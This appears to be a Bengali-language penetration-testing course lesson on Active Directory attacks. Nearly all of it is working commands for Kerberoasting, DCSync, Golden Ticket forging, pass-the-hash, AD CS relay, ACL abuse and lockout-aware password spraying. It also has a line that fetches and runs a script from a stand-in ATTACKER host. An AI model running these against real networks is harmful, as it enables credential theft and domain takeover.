# ক্লাস ২১: Active Directory Attacks — Kerberoasting, DCSync, BloodHound, Golden Ticket 🏛️

> **লেভেল:** Advanced | **সময়:** ৬ ঘণ্টা | **পূর্বশর্ত:** Windows (ক্লাস ১৯), Networking

---

## 🎯 এই ক্লাসে যা শিখব

- AD structure ও attack surface
- BloodHound — AD graph analysis
- Kerberoasting — Service account hash crack
- ASREPRoasting — Pre-auth disabled accounts
- Pass-the-Hash / Pass-the-Ticket
- DCSync — Domain admin hash dump
- Golden Ticket / Silver Ticket
- AD CS (Certificate Services) attacks
- LDAP enumeration

---

## 🏛️ AD Attack Surface Overview

```
Active Directory Domain:
  Domain Controller (DC):  brain of AD
  → stores NTDS.dit (all password hashes)
  → runs Kerberos KDC
  → handles authentication

Attack Path:
  Low-priv user
    ↓ Kerberoasting / ASREPRoast
  Service account hash
    ↓ Crack hash
  Service account password
    ↓ Lateral movement
  Privileged computer/user
    ↓ DCSync / Token impersonation
  Domain Admin
    ↓ DCSync NTDS.dit
  All hashes → full domain compromise!

Key Tools:
- BloodHound + SharpHound/neo4j (attack path mapping)
- impacket suite (Python AD tools)
- CrackMapExec (CME)
- Rubeus (Kerberos attacks, Windows)
- mimikatz (credential dumping)
- PowerView / PowerSploit (enumeration)
```

---

## 👁️ AD Enumeration

```bash
# ══════════════════════════════════════
# LDAP ENUMERATION (without credentials)
# ══════════════════════════════════════
# Basic LDAP query:
ldapsearch -x -H ldap://DC_IP -b "DC=domain,DC=com"

# Enumerate users (no auth):
ldapsearch -x -H ldap://DC_IP -b "DC=domain,DC=com" \
    "(objectClass=user)" sAMAccountName

# Enum all computers:
ldapsearch -x -H ldap://DC_IP -b "DC=domain,DC=com" \
    "(objectClass=computer)" sAMAccountName dNSHostName

# ══════════════════════════════════════
# POWERVIEW (Windows, with creds)
# ══════════════════════════════════════
# Import PowerView:
Import-Module .\PowerView.ps1
# Or: iex(iwr http://ATTACKER/PowerView.ps1)

# Basic enum:
Get-Domain                      # domain info
Get-DomainController            # DC list
Get-DomainUser                  # all users
Get-DomainGroup                 # all groups
Get-DomainComputer              # all computers

# Find admins:
Get-DomainGroupMember "Domain Admins"
Get-DomainGroupMember "Enterprise Admins"

# Find interesting properties:
Get-DomainUser -Properties SamAccountName,LastLogon,BadPwdCount,Description
# Check Description field for passwords!

# Find admin sessions (where admins are logged in):
Find-DomainUserLocation        # where are Domain Admins logged in?

# ACL analysis:
Get-ObjectAcl -Identity "Domain Admins" -ResolveGUIDs | \
    Where-Object {$_.ActiveDirectoryRights -match "GenericAll|WriteDacl|WriteProperty"}

# ══════════════════════════════════════
# IMPACKET ENUMERATION (Linux, with creds)
# ══════════════════════════════════════
# List users:
impacket-GetADUsers -all DOMAIN/user:password@DC_IP

# List computers:
impacket-GetADUsers -all DOMAIN/user:password@DC_IP -filter "(objectClass=computer)"

# SMB enumeration:
impacket-smbclient DOMAIN/user:password@DC_IP

# RPC enumeration:
impacket-rpcdump DOMAIN/user:password@DC_IP
```

---

## 🩸 BloodHound — Attack Path Visualization

```bash
# BloodHound: Neo4j graph database + visualization
# Shows attack paths to Domain Admin!

# ══════════════════════════════════════
# SETUP (attacker machine)
# ══════════════════════════════════════
# Install:
sudo apt install bloodhound -y

# Or from GitHub:
# Download: https://github.com/BloodHoundAD/BloodHound/releases

# Start neo4j:
sudo neo4j console
# Browser: http://localhost:7474
# Login: neo4j/neo4j → change password

# Start BloodHound:
sudo bloodhound

# ══════════════════════════════════════
# DATA COLLECTION (on target network)
# ══════════════════════════════════════

# Method 1: SharpHound (Windows, most complete)
# Upload SharpHound.exe to target
.\SharpHound.exe -c All    # collect everything
.\SharpHound.exe -c All --stealth   # stealthier
.\SharpHound.exe -c DCOnly  # only DC data (faster)

# Method 2: SharpHound.ps1 (PowerShell)
Import-Module .\SharpHound.ps1
Invoke-BloodHound -CollectionMethod All

# Method 3: BloodHound.py (Linux, remote!)
pip3 install bloodhound
bloodhound-python -u user -p password -d DOMAIN \
    -ns DC_IP -c All
# Creates JSON files in current dir

# ══════════════════════════════════════
# ANALYSIS (in BloodHound)
# ══════════════════════════════════════
# Import ZIP/JSON → Upload Data button

# Pre-built queries (Analysis tab):
# ✓ Find all Domain Admins
# ✓ Find Shortest Paths to Domain Admins
# ✓ Find Principals with DCSync Rights
# ✓ Shortest Paths to Unconstrained Delegation Systems
# ✓ Find Computers where Domain Users are Local Admin

# Key edges (relationships):
# GenericAll  → Full control of object!
# WriteDacl   → Can modify ACLs
# WriteOwner  → Can take ownership
# GenericWrite → Can write properties
# ForceChangePassword → Change password without knowing current
# MemberOf    → Group membership

# Custom Cypher query:
# Find all paths from USER to Domain Admins:
MATCH p=shortestPath((u:User {name:"USER@DOMAIN"})-[*1..]->(g:Group {name:"DOMAIN ADMINS@DOMAIN"}))
RETURN p
```

---

## 🎫 Kerberoasting

```bash
# Service accounts have SPNs (Service Principal Names)
# ANY authenticated user can request Kerberos TGS ticket
# Ticket encrypted with service account's NTLM hash!
# → Crack offline without touching service account

# ══════════════════════════════════════
# FROM LINUX (impacket)
# ══════════════════════════════════════
# Get all kerberoastable accounts:
impacket-GetUserSPNs DOMAIN/user:password -dc-ip DC_IP

# Request and dump tickets:
impacket-GetUserSPNs DOMAIN/user:password -dc-ip DC_IP -request

# Save to file:
impacket-GetUserSPNs DOMAIN/user:password -dc-ip DC_IP \
    -request -outputfile kerberoast_hashes.txt

# ══════════════════════════════════════
# FROM WINDOWS (Rubeus)
# ══════════════════════════════════════
.\Rubeus.exe kerberoast          # all accounts
.\Rubeus.exe kerberoast /outfile:hashes.txt
.\Rubeus.exe kerberoast /user:svc_sqlserver  # specific account

# PowerView:
Invoke-Kerberoast | fl       # get tickets
Invoke-Kerberoast -OutputFormat Hashcat | Select-Object -ExpandProperty Hash

# ══════════════════════════════════════
# CRACK THE HASHES
# ══════════════════════════════════════
# hashcat -m 13100 = Kerberos TGS-REP hash
hashcat -a 0 -m 13100 kerberoast_hashes.txt rockyou.txt
hashcat -a 0 -m 13100 kerberoast_hashes.txt rockyou.txt \
    -r /usr/share/hashcat/rules/best64.rule

# John:
john kerberoast_hashes.txt --wordlist=rockyou.txt \
    --format=krb5tgs
```

---

## 🧟 ASREPRoasting

```bash
# If "Do not require Kerberos preauthentication" enabled:
# Anyone can request encrypted auth data → crack offline
# No creds needed!

# ══════════════════════════════════════
# FROM LINUX (no creds needed!)
# ══════════════════════════════════════
# If you have a user list:
impacket-GetNPUsers DOMAIN/ -no-pass \
    -usersfile users.txt -dc-ip DC_IP -format hashcat

# With credentials (find vulnerable users automatically):
impacket-GetNPUsers DOMAIN/user:password -dc-ip DC_IP -format hashcat

# ══════════════════════════════════════
# FROM WINDOWS
# ══════════════════════════════════════
# Rubeus:
.\Rubeus.exe asreproast
.\Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt

# PowerView find vulnerable accounts:
Get-DomainUser -PreauthNotRequired -Properties SamAccountName

# ══════════════════════════════════════
# CRACK
# ══════════════════════════════════════
hashcat -a 0 -m 18200 asrep_hashes.txt rockyou.txt
john asrep_hashes.txt --wordlist=rockyou.txt --format=krb5asrep
```

---

## 🔄 Pass-the-Hash (PTH)

```bash
# NTLM auth accepts hash instead of password!
# No need to crack → use hash directly

# ══════════════════════════════════════
# CME Pass-the-Hash
# ══════════════════════════════════════
cme smb TARGET -u administrator -H 'NTLM_HASH_HERE' --local-auth
cme smb 192.168.1.0/24 -u administrator -H 'NTLM_HASH'  # spray network!

# Execute command:
cme smb TARGET -u administrator -H 'HASH' -x "whoami"

# ══════════════════════════════════════
# impacket PTH
# ══════════════════════════════════════
impacket-psexec DOMAIN/administrator@TARGET -hashes ':NTLM_HASH'
impacket-wmiexec DOMAIN/administrator@TARGET -hashes ':NTLM_HASH'
impacket-smbexec DOMAIN/administrator@TARGET -hashes ':NTLM_HASH'

# Format: -hashes LM:NTLM (LM can be empty ":NTLM")

# ══════════════════════════════════════
# Pass-the-Ticket (PtT)
# ══════════════════════════════════════
# Use Kerberos ticket instead of password/hash

# Rubeus (Windows):
.\Rubeus.exe dump /service:krbtgt    # dump all tickets
.\Rubeus.exe ptt /ticket:base64_ticket  # inject ticket

# mimikatz:
sekurlsa::tickets /export   # export .kirbi files
kerberos::ptt ticket.kirbi  # inject ticket
```

---

## 🔁 DCSync Attack

```bash
# DCSync: Pretend to be a DC, request domain replication
# Gets ALL password hashes from NTDS.dit!
# Requires: Domain Admin OR replication rights (GenericAll/WriteDacl)

# ══════════════════════════════════════
# impacket (from Linux)
# ══════════════════════════════════════
# Specific user:
impacket-secretsdump DOMAIN/DomainAdmin:Password@DC_IP -just-dc-user Administrator

# All users:
impacket-secretsdump DOMAIN/DomainAdmin:Password@DC_IP -just-dc

# With hash (PTH):
impacket-secretsdump DOMAIN/DomainAdmin@DC_IP -hashes ':NTLM_HASH' -just-dc

# Output:
# Administrator:500:LM_HASH:NTLM_HASH:::
# krbtgt:502:LM_HASH:NTLM_HASH:::
# user1:1001:LM:NTLM:::

# ══════════════════════════════════════
# mimikatz (from Windows)
# ══════════════════════════════════════
lsadump::dcsync /domain:DOMAIN /user:Administrator
lsadump::dcsync /domain:DOMAIN /all /csv  # all users
```

---

## 🥇 Golden Ticket Attack

```bash
# Golden Ticket: Forge ANY Kerberos ticket using krbtgt hash
# Unlimited persistence! Works even after password resets
# (until krbtgt password changed TWICE)

# Need: krbtgt NTLM hash + Domain SID

# ══════════════════════════════════════
# REQUIREMENTS
# ══════════════════════════════════════
# Get krbtgt hash (via DCSync):
impacket-secretsdump DOMAIN/Admin@DC_IP -just-dc-user krbtgt
# krbtgt::502:LM:NTLM:::  ← NTLM hash

# Get Domain SID:
impacket-lookupsid DOMAIN/user:password@DC_IP | grep "Domain SID"
# Or PowerShell: (Get-ADDomain).DomainSID

# ══════════════════════════════════════
# FORGE GOLDEN TICKET
# ══════════════════════════════════════
# impacket-ticketer:
impacket-ticketer -nthash KRBTGT_NTLM \
    -domain-sid DOMAIN_SID \
    -domain DOMAIN.COM \
    -user administrator \
    administrator.ccache

# Set ticket as auth:
export KRB5CCNAME=administrator.ccache
impacket-psexec -k -no-pass DOMAIN/administrator@DC_IP
# → SYSTEM on DC!

# ══════════════════════════════════════
# mimikatz Golden Ticket (Windows)
# ══════════════════════════════════════
kerberos::golden /user:Administrator \
    /domain:DOMAIN.COM \
    /sid:DOMAIN_SID \
    /krbtgt:KRBTGT_NTLM_HASH \
    /ticket:golden.kirbi

kerberos::ptt golden.kirbi      # inject ticket
dir \\DC\C$                     # access DC!

# ══════════════════════════════════════
# SILVER TICKET (specific service)
# ══════════════════════════════════════
# Forge service ticket for specific service
# Requires: service account NTLM hash
impacket-ticketer -nthash SERVICE_NTLM \
    -domain-sid DOMAIN_SID \
    -domain DOMAIN.COM \
    -spn cifs/TARGET.DOMAIN.COM \
    -user administrator \
    silver.ccache
```

---

## 📜 AD CS Attacks (Certificate Services)

```bash
# AD CS: Active Directory Certificate Services (PKI)
# Misconfigured → can get Domain Admin cert!

# Tool: Certipy
pip3 install certipy-ad

# ══════════════════════════════════════
# FIND VULNERABLE TEMPLATES
# ══════════════════════════════════════
certipy find -u user@DOMAIN -p password -dc-ip DC_IP
# Saves: .json and .txt with vulnerabilities highlighted

# ══════════════════════════════════════
# ESC1: Template allows SAN (Subject Alt Name)
# ══════════════════════════════════════
# If template allows SAN + client can specify:
certipy req -u user@DOMAIN -p password -ca 'CA_NAME' \
    -template 'VulnerableTemplate' \
    -upn administrator@DOMAIN \
    -dc-ip DC_IP

# Get ticket from certificate:
certipy auth -pfx administrator.pfx -dc-ip DC_IP
# → administrator NTLM hash!

# ══════════════════════════════════════
# ESC8: NTLM relay to AD CS HTTP endpoint
# ══════════════════════════════════════
# Start impacket relay to ADCS web enrollment:
impacket-ntlmrelayx -t http://CA_SERVER/certsrv/certfnsh.asp \
    -smb2support --adcs --template 'DomainController'

# Trigger auth from DC (e.g., PrinterBug/PetitPotam):
python3 PetitPotam.py ATTACKER_IP DC_IP
# → Gets DC certificate → admin ticket!
```

---

## 🔑 ACL Abuse

```bash
# BloodHound shows GenericAll/WriteDacl edges
# These allow object manipulation!

# ══════════════════════════════════════
# GenericAll over user → change password
# ══════════════════════════════════════
# PowerView:
Set-DomainUserPassword -Identity victim_user \
    -AccountPassword (ConvertTo-SecureString 'NewPass123!' -AsPlainText -Force)

# impacket:
impacket-changepasswd DOMAIN/attacker:pass@DC_IP \
    -newpasswd 'NewPass123!' -altuser victim_user

# ══════════════════════════════════════
# GenericAll over group → add member
# ══════════════════════════════════════
Add-DomainGroupMember -Identity 'Domain Admins' -Members 'attacker_user'

# ══════════════════════════════════════
# WriteDacl → give yourself GenericAll
# ══════════════════════════════════════
Add-ObjectAcl -TargetIdentity "Domain Admins" \
    -PrincipalIdentity attacker_user -Rights All

# ══════════════════════════════════════
# ForceChangePassword
# ══════════════════════════════════════
Set-DomainUserPassword -Identity victim \
    -AccountPassword (ConvertTo-SecureString 'Hacked123!' -AsPlainText -Force) -Verbose
```

---

## 🎩 Pro Tips

```bash
# Tip 1: Password spray (avoid lockout!)
# Lockout typically after 5 bad attempts
# Spray 1-3 passwords per user
cme smb DC_IP -u users.txt -p 'Welcome1' --continue-on-success
# Wait 30+ minutes between sprays

# Tip 2: BloodHound show shortest path
# Right-click on "Domain Admins" → "Shortest Paths to Here"
# Shows exactly what to compromise!

# Tip 3: Unconstrained delegation = DC!
# Kerberos unconstrained delegation machines cache all tickets!
Get-DomainComputer -Unconstrained
# Compromise that machine → get krbtgt → Golden Ticket!

# Tip 4: Constrained delegation abuse
Get-DomainComputer -TrustedToAuth
# Use Rubeus s4u extension for constrained delegation attack

# Tip 5: LAPS (Local Admin Password Solution)
# Check if LAPS deployed:
Get-DomainObject -Identity TARGET_COMPUTER -Properties ms-MCS-AdmPwd
# If you can read ms-MCS-AdmPwd → local admin password!
```

---

## ✅ চেকলিস্ট

- [ ] BloodHound setup ও data collection করেছি
- [ ] Domain Admins-এ shortest path খুঁজেছি
- [ ] Kerberoasting করে hash crack করেছি
- [ ] ASREPRoasting করেছি (credential-less!)
- [ ] Pass-the-Hash দিয়ে lateral movement করেছি
- [ ] DCSync করে krbtgt hash dump করেছি
- [ ] Golden Ticket forge করেছি
- [ ] AD CS ESC1/ESC8 attack করেছি (lab)
- [ ] HackTheBox AD machine complete করেছি
